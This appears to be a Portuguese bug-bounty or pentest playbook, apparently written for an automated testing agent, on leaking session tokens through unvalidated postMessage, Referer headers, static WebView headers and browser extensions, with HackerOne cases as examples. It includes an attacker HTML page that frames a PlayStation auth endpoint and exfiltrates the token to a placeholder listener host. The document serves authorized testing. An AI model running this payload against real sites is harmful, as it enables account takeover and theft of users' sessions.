---
title: Misconfig — postMessage e vazamento de token
tags: [misconfig, postmessage, token, referer, oauth, webview, xoxs, targetorigin, session]
upstream: hexbrainai.com (HackerOne #826394 PlayStation postMessage, #835437 PlayStation Referer, #207170 Slack XOXS, #3475626 LinkedIn WebViewer, #389108 Grammarly, #207042 Marketo/HackerOne)
---

# Misconfig — postMessage e vazamento de token

> Tokens de sessão/API que atravessam janelas via `postMessage` sem checar
> `origin`/`targetOrigin`, ou que vazam por `Referer`/header estático, entregam a
> conta ao atacante. A prova é o token chegando ao **seu** domínio.

## Quando usar

- Fluxos de **OAuth/iframe** que trocam token entre `my.alvo.com` e
  `auth.alvo.com`.
- Apps com `postMessage`, `window.opener`, `WebView`, "login com popup".
- Você vê token em URL (`#access_token`, `?code`), header `Referer`, ou campo
  estático em app mobile.

## 1. postMessage sem `targetOrigin`

PlayStation #826394: `response.html` enviava o token via `postMessage` sem validar
o destino; um frame do atacante (`targetOrigin: *`) recebia o token de
autorização.

```html
<!-- página do atacante que enquadra o fluxo -->
<iframe src="https://my.playstation.com/auth/response.html?requestID=...&targetOrigin=*"></iframe>
<script>
window.addEventListener('message', e => {
  // token de autorização chega aqui
  new Image().src = 'https://LISTENER/rce93471?t=' + encodeURIComponent(JSON.stringify(e.data));
});
</script>
```

Sinais no JS do alvo: `postMessage(data, '*')`, `e.origin` não checado,
`targetOrigin` vindo de parâmetro (`targetOrigin=...`).

## 2. Token no `Referer`

PlayStation #835437: `access_token` em URL vazava pelo header `Referer` para
recursos de terceiros carregados na página. Se a página com o token em `#`/`?`
carrega imagem/script externo, o `Referer` leva o token.

Teste: abra a URL de retorno com token e veja se ela carrega recursos externos;
o `Referer` enviado a eles contém o token.

## 3. Slack XOXS tokens (#207170)

`postMessage` fraco + redirect de call-popup para o domínio do time → roubo de
tokens XOXS (sessão Slack). Padrão: `window.opener.postMessage(token, '*')` com
popup controlável.

## 4. WebView / header estático (LinkedIn #3475626)

`WebViewerFragment.CUSTOM_HEADERS` era um campo **estático nunca limpo**: cookies
de uma navegação anterior eram reenviados a URLs subsequentes (incluindo do
atacante), vazando sessão. Em apps Android, procure headers/cookies estáticos
reutilizados entre `loadUrl`.

## 5. Grammarly extension origin (#389108)

Comando `tracking` permitia requisições cegas com os cookies do usuário a partir
da origem da extensão. Padrão: extensão expõe mensagem que faz fetch arbitrário
com credenciais.

## 6. Provar o vazamento

| Vetor | Prova |
|---|---|
| postMessage | listener recebe o token no seu domínio |
| Referer | requisição ao seu servidor com `Referer` contendo token |
| WebView header | cookie de sessão chegando ao seu host |
| extensão | requisição com cookies do usuário ao seu host |

Sempre caminho único (`/misconf-93471`) e timestamp.

## Evidência mínima (`record_finding`)

- `fluxo` + o trecho de JS/config que não valida origin/limpa header.
- `evidence`: linha do listener com o token (mascarado) e caminho único; ou
  `Referer` capturado.
- `control_evidence`: o mesmo fluxo sem o frame/redirect do atacante (token não
  sai).
- `impact`: qual conta/sessão o token abre.

## Cobertura (`record_coverage`)

- `postmessage` — `targetOrigin` validado?
- `origin` — `e.origin` checado?
- `referer` — token vaza por Referer?
- `webview` — header estático/cookie reutilizado?
- `impacto` — ATO confirmado?

## Falsos positivos e kill signals

- `postMessage` com `targetOrigin` **fixo** no domínio correto.
- `e.origin` validado contra allowlist.
- Token em `#fragment` **não** vai no `Referer` (fragment não é enviado).
- `Referrer-Policy: no-referrer` presente.
- Header limpo antes de cada `loadUrl`.

## Orçamento e parada

- Comece por `postMessage` (mais direto) e `Referer`; depois WebView/extensão.
- Prova mínima: token no listener com caminho único.
- Se origin é validado, registre `protegido` e passe adiante.
